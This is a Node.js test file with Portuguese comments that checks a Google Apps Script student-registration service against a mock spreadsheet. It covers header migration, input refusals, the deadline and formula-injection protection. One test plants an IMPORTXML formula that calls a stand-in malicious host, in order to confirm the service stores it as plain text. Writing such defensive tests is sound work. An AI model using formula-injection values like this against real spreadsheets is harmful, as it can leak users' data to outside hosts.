/* Exercita o Codigo.gs real dentro de um Google Sheets de mentira. Cobre a
   migracao do cabecalho de 5 para 6 colunas, o merge entre disciplina e
   codigo de presenca, as recusas, o prazo e a protecao contra injecao de
   formula.

   Uso:  node ferramentas/apps_script/teste_codigo.js  */
'use strict';
const fs = require('fs');
const vm = require('vm');
const crypto = require('crypto');

const CAMINHO = process.argv[2] ||
  require('path').join(__dirname, 'Codigo.gs');

/* ------------------------------------------------- planilha de mentira */

function Folha(nome, linhas) {
  this.nome = nome;
  this.dados = (linhas || []).map(function (l) { return l.slice(); });
  this.formato = {};        /* "r,c" -> '@' */
  this.formula = {};        /* "r,c" -> true quando virou formula viva */
  this.congelada = 0;
}

Folha.prototype.largura = function () {
  return this.dados.reduce(function (m, l) { return Math.max(m, l.length); }, 0);
};
Folha.prototype.getLastRow = function () { return this.dados.length; };
Folha.prototype.getLastColumn = function () { return this.largura(); };
Folha.prototype.getMaxRows = function () { return Math.max(this.dados.length, 1000); };
Folha.prototype.setFrozenRows = function (n) { this.congelada = n; };

Folha.prototype.getRange = function (r, c, nr, nc) {
  if (typeof r !== 'number') throw new Error('getRange com A1 nao suportado: ' + r);
  return new Faixa(this, r, c, nr === undefined ? 1 : nr, nc === undefined ? 1 : nc);
};
Folha.prototype.getDataRange = function () {
  return new Faixa(this, 1, 1, Math.max(this.getLastRow(), 1),
                   Math.max(this.getLastColumn(), 1));
};

function Faixa(folha, r, c, nr, nc) {
  this.f = folha; this.r = r; this.c = c; this.nr = nr; this.nc = nc;
}

Faixa.prototype.getDisplayValues = function () {
  const saida = [];
  for (let i = 0; i < this.nr; i++) {
    const linha = this.f.dados[this.r - 1 + i] || [];
    const fila = [];
    for (let j = 0; j < this.nc; j++) {
      const v = linha[this.c - 1 + j];
      fila.push(v === undefined || v === null ? '' : String(v));
    }
    saida.push(fila);
  }
  return saida;
};

Faixa.prototype.setNumberFormat = function (fmt) {
  for (let i = 0; i < this.nr; i++) {
    for (let j = 0; j < this.nc; j++) {
      this.f.formato[(this.r + i) + ',' + (this.c + j)] = fmt;
    }
  }
  return this;
};

Faixa.prototype.setValues = function (valores) {
  for (let i = 0; i < this.nr; i++) {
    const r = this.r - 1 + i;
    while (this.f.dados.length <= r) this.f.dados.push([]);
    for (let j = 0; j < this.nc; j++) {
      const c = this.c - 1 + j;
      const v = valores[i][j];
      while (this.f.dados[r].length <= c) this.f.dados[r].push('');
      this.f.dados[r][c] = v === undefined || v === null ? '' : String(v);
      /* O Sheets so cria formula se a celula NAO estiver formatada como texto. */
      const chave = (r + 1) + ',' + (c + 1);
      if (typeof v === 'string' && v.charAt(0) === '=' && this.f.formato[chave] !== '@') {
        this.f.formula[chave] = true;
      }
    }
  }
  return this;
};

function Planilha(folhas) { this.folhas = folhas || {}; }
Planilha.prototype.getSheetByName = function (n) { return this.folhas[n] || null; };
Planilha.prototype.insertSheet = function (n) {
  this.folhas[n] = new Folha(n, []);
  return this.folhas[n];
};

/* ----------------------------------------------------- carregar o script */

function carregar(planilha) {
  const ctx = {
    SpreadsheetApp: { getActive: function () { return planilha; } },
    LockService: {
      getScriptLock: function () {
        return { waitLock: function () {}, releaseLock: function () {} };
      }
    },
    ContentService: {
      MimeType: { JSON: 'json' },
      createTextOutput: function (t) {
        return { conteudo: t, setMimeType: function () { return this; } };
      }
    },
    Utilities: {
      DigestAlgorithm: { SHA_256: 'sha256' },
      Charset: { UTF_8: 'utf8' },
      formatDate: function () { return '01/01/2026 10:00:00'; },
      computeDigest: function (_alg, texto) {
        const b = crypto.createHash('sha256').update(texto, 'utf8').digest();
        /* o Apps Script devolve bytes com sinal */
        return Array.prototype.map.call(b, function (x) { return x > 127 ? x - 256 : x; });
      }
    }
  };
  vm.createContext(ctx);
  vm.runInContext(fs.readFileSync(CAMINHO, 'utf8'), ctx);
  return ctx;
}

function post(ctx, corpo) {
  const r = ctx.doPost({ postData: { contents: JSON.stringify(corpo) } });
  return JSON.parse(r.conteudo);
}

function hash(t) { return crypto.createHash('sha256').update(t, 'utf8').digest('hex'); }

/* ------------------------------------------------------------- cenarios */

const TOKEN = 'a1b2c3d4e5f60718293a4b5c6d7e8f90';
const TOKEN2 = '00112233445566778899aabbccddeeff';

function montar(linhasEscolhas, cabecalhoAntigo) {
  const alunos = new Folha('Alunos', [
    ['token_sha256', 'matricula', 'nome', 'ponto', 'disciplinas'],
    [hash(TOKEN), '1142725371', 'Ana Souza', '0,5',
     'Compiladores | Redes de Computadores'],
    [hash(TOKEN2), '1142725372', 'Bento Lima', '0,7', 'Compiladores']
  ]);
  const folhas = { Alunos: alunos };
  if (linhasEscolhas) {
    const cab = cabecalhoAntigo
      ? ['atualizado_em', 'matricula', 'nome', 'ponto', 'disciplina']
      : ['atualizado_em', 'matricula', 'nome', 'ponto', 'disciplina',
         'Cod. de Presença'];
    folhas.Escolhas = new Folha('Escolhas', [cab].concat(linhasEscolhas));
  }
  return new Planilha(folhas);
}

let falhas = 0;
function conferir(nome, condicao, detalhe) {
  if (condicao) { console.log('  ok   ' + nome); }
  else { falhas++; console.log('  FALHA ' + nome + (detalhe ? ' -> ' + detalhe : '')); }
}

console.log('\n1. Aba Escolhas legada (5 colunas) com escolha ja feita');
{
  const p = montar([['10/11/2026 09:00:00', '1142725371', 'Ana Souza', '0,5',
                     'Compiladores']], true);
  const ctx = carregar(p);
  const c = post(ctx, { acao: 'consultar', token: TOKEN });
  conferir('consultar devolve a disciplina', c.escolha.disciplina === 'Compiladores',
           JSON.stringify(c));
  conferir('codigo vem vazio', c.escolha.codigo === '', JSON.stringify(c.escolha));

  const r = post(ctx, { acao: 'registrar', token: TOKEN, codigo: 'XK49-7T' });
  conferir('registrar so o codigo responde ok', r.ok === true, JSON.stringify(r));
  conferir('disciplina preservada', r.escolha.disciplina === 'Compiladores',
           JSON.stringify(r.escolha));
  conferir('codigo gravado', r.escolha.codigo === 'XK49-7T');

  const esc = p.folhas.Escolhas;
  conferir('cabecalho migrado para 6 colunas',
           esc.dados[0][5] === 'Cod. de Presença', JSON.stringify(esc.dados[0]));
  conferir('a linha do aluno nao duplicou', esc.dados.length === 2,
           'linhas=' + esc.dados.length);
  conferir('Historico recebeu a gravacao',
           p.folhas.Historico && p.folhas.Historico.dados.length === 2,
           p.folhas.Historico ? 'linhas=' + p.folhas.Historico.dados.length : 'sem aba');
}

console.log('\n2. Aluno sem linha informa so o codigo');
{
  const p = montar(null);
  const ctx = carregar(p);
  const r = post(ctx, { acao: 'registrar', token: TOKEN, codigo: 'ZZ10' });
  conferir('responde ok', r.ok === true, JSON.stringify(r));
  conferir('disciplina fica vazia', r.escolha.disciplina === '');
  const c = post(ctx, { acao: 'consultar', token: TOKEN });
  conferir('consultar devolve o codigo', c.escolha.codigo === 'ZZ10');
  conferir('consultar nao inventa disciplina', c.escolha.disciplina === '');

  const r2 = post(ctx, { acao: 'registrar', token: TOKEN, disciplina: 'Redes de Computadores' });
  conferir('depois escolhe a disciplina', r2.escolha.disciplina === 'Redes de Computadores');
  conferir('e o codigo sobrevive', r2.escolha.codigo === 'ZZ10', JSON.stringify(r2.escolha));
}

console.log('\n3. Apagar o codigo digitado errado');
{
  const p = montar(null);
  const ctx = carregar(p);
  post(ctx, { acao: 'registrar', token: TOKEN, disciplina: 'Compiladores', codigo: 'ERRADO' });
  const r = post(ctx, { acao: 'registrar', token: TOKEN, codigo: '' });
  conferir('codigo apagado', r.escolha.codigo === '', JSON.stringify(r.escolha));
  conferir('disciplina intacta', r.escolha.disciplina === 'Compiladores');
}

console.log('\n4. Recusas');
{
  const p = montar(null);
  const ctx = carregar(p);
  const a = post(ctx, { acao: 'registrar', token: 'ffffffffffffffffffffffffffffffff', codigo: 'X' });
  conferir('token desconhecido', a.erro === 'nao_autorizado', JSON.stringify(a));
  const b = post(ctx, { acao: 'registrar', token: TOKEN, disciplina: 'Cálculo III' });
  conferir('disciplina fora da lista', b.erro === 'disciplina_invalida', JSON.stringify(b));
  const c = post(ctx, { acao: 'registrar', token: TOKEN2, disciplina: 'Redes de Computadores' });
  conferir('disciplina de outro aluno', c.erro === 'disciplina_invalida', JSON.stringify(c));
  const d = post(ctx, { acao: 'registrar', token: TOKEN, codigo: '   ' });
  conferir('so espaco em branco e nada', d.erro === 'nada_para_registrar', JSON.stringify(d));
  const e = post(ctx, { acao: 'registrar', token: TOKEN });
  conferir('pedido sem campo nenhum', e.erro === 'nada_para_registrar', JSON.stringify(e));
  const f = post(ctx, { acao: 'bisbilhotar', token: TOKEN });
  conferir('acao desconhecida', f.erro === 'acao_desconhecida', JSON.stringify(f));
}

console.log('\n5. Prazo encerrado');
{
  const p = montar(null);
  const ctx = carregar(p);
  ctx.PRAZO = '2020-01-01T00:00:00-03:00';
  const r = post(ctx, { acao: 'registrar', token: TOKEN, codigo: 'X1' });
  conferir('recusa gravacao', r.erro === 'prazo_encerrado', JSON.stringify(r));
  const c = post(ctx, { acao: 'consultar', token: TOKEN });
  conferir('consulta continua aberta', c.ok === true && c.aberto === false,
           JSON.stringify(c));
}

console.log('\n6. Codigo malicioso e codigo malformado');
{
  const p = montar(null);
  const ctx = carregar(p);
  const r = post(ctx, { acao: 'registrar', token: TOKEN,
                        codigo: '=IMPORTXML("http://mal.example/x","//a")' });
  conferir('aceita como texto', r.ok === true, JSON.stringify(r));
  const esc = p.folhas.Escolhas;
  const formulas = Object.keys(esc.formula).length +
                   Object.keys(p.folhas.Historico.formula).length;
  conferir('nenhuma formula viva foi criada', formulas === 0,
           JSON.stringify(esc.formula));
  conferir('coluna do codigo formatada como texto',
           esc.formato['2,6'] === '@', JSON.stringify(esc.formato['2,6']));

  const longo = 'A'.repeat(200);
  const r2 = post(ctx, { acao: 'registrar', token: TOKEN, codigo: longo });
  conferir('trunca em 60', r2.escolha.codigo.length === 60,
           'tamanho=' + r2.escolha.codigo.length);

  const r3 = post(ctx, { acao: 'registrar', token: TOKEN,
                         codigo: '  ab \n cd \t ef  ' });
  conferir('normaliza espacos e quebras', r3.escolha.codigo === 'ab cd ef',
           JSON.stringify(r3.escolha.codigo));

  const r4 = post(ctx, { acao: 'registrar', token: TOKEN, codigo: 12345 });
  conferir('numero vira texto', r4.ok && r4.escolha.codigo === '12345',
           JSON.stringify(r4));

  const r5 = post(ctx, { acao: 'registrar', token: TOKEN, codigo: { a: 1 } });
  conferir('objeto nao vira "[object Object]"',
           r5.erro === 'nada_para_registrar', JSON.stringify(r5));
  const c5 = post(ctx, { acao: 'consultar', token: TOKEN });
  conferir('e o codigo anterior continua',
           c5.escolha.codigo === '12345', JSON.stringify(c5.escolha));
}

console.log('\n7. Dois alunos nao se atrapalham');
{
  const p = montar(null);
  const ctx = carregar(p);
  post(ctx, { acao: 'registrar', token: TOKEN, disciplina: 'Compiladores', codigo: 'AAA' });
  post(ctx, { acao: 'registrar', token: TOKEN2, disciplina: 'Compiladores', codigo: 'BBB' });
  const a = post(ctx, { acao: 'consultar', token: TOKEN });
  const b = post(ctx, { acao: 'consultar', token: TOKEN2 });
  conferir('aluno 1 intacto', a.escolha.codigo === 'AAA', JSON.stringify(a.escolha));
  conferir('aluno 2 intacto', b.escolha.codigo === 'BBB', JSON.stringify(b.escolha));
  conferir('duas linhas na aba', p.folhas.Escolhas.dados.length === 3,
           'linhas=' + p.folhas.Escolhas.dados.length);
  conferir('Historico com as duas gravacoes',
           p.folhas.Historico.dados.length === 3,
           'linhas=' + p.folhas.Historico.dados.length);
  conferir('matricula gravada como texto',
           p.folhas.Escolhas.formato['2,2'] === '@');
}

console.log('\n8. doGet continua respondendo');
{
  const ctx = carregar(montar(null));
  const r = JSON.parse(ctx.doGet().conteudo);
  conferir('servico identificado', r.ok === true && r.servico === 'registro-disciplina',
           JSON.stringify(r));
}

console.log(falhas ? '\n' + falhas + ' FALHA(S)\n' : '\nTudo passou.\n');
process.exit(falhas ? 1 : 0);
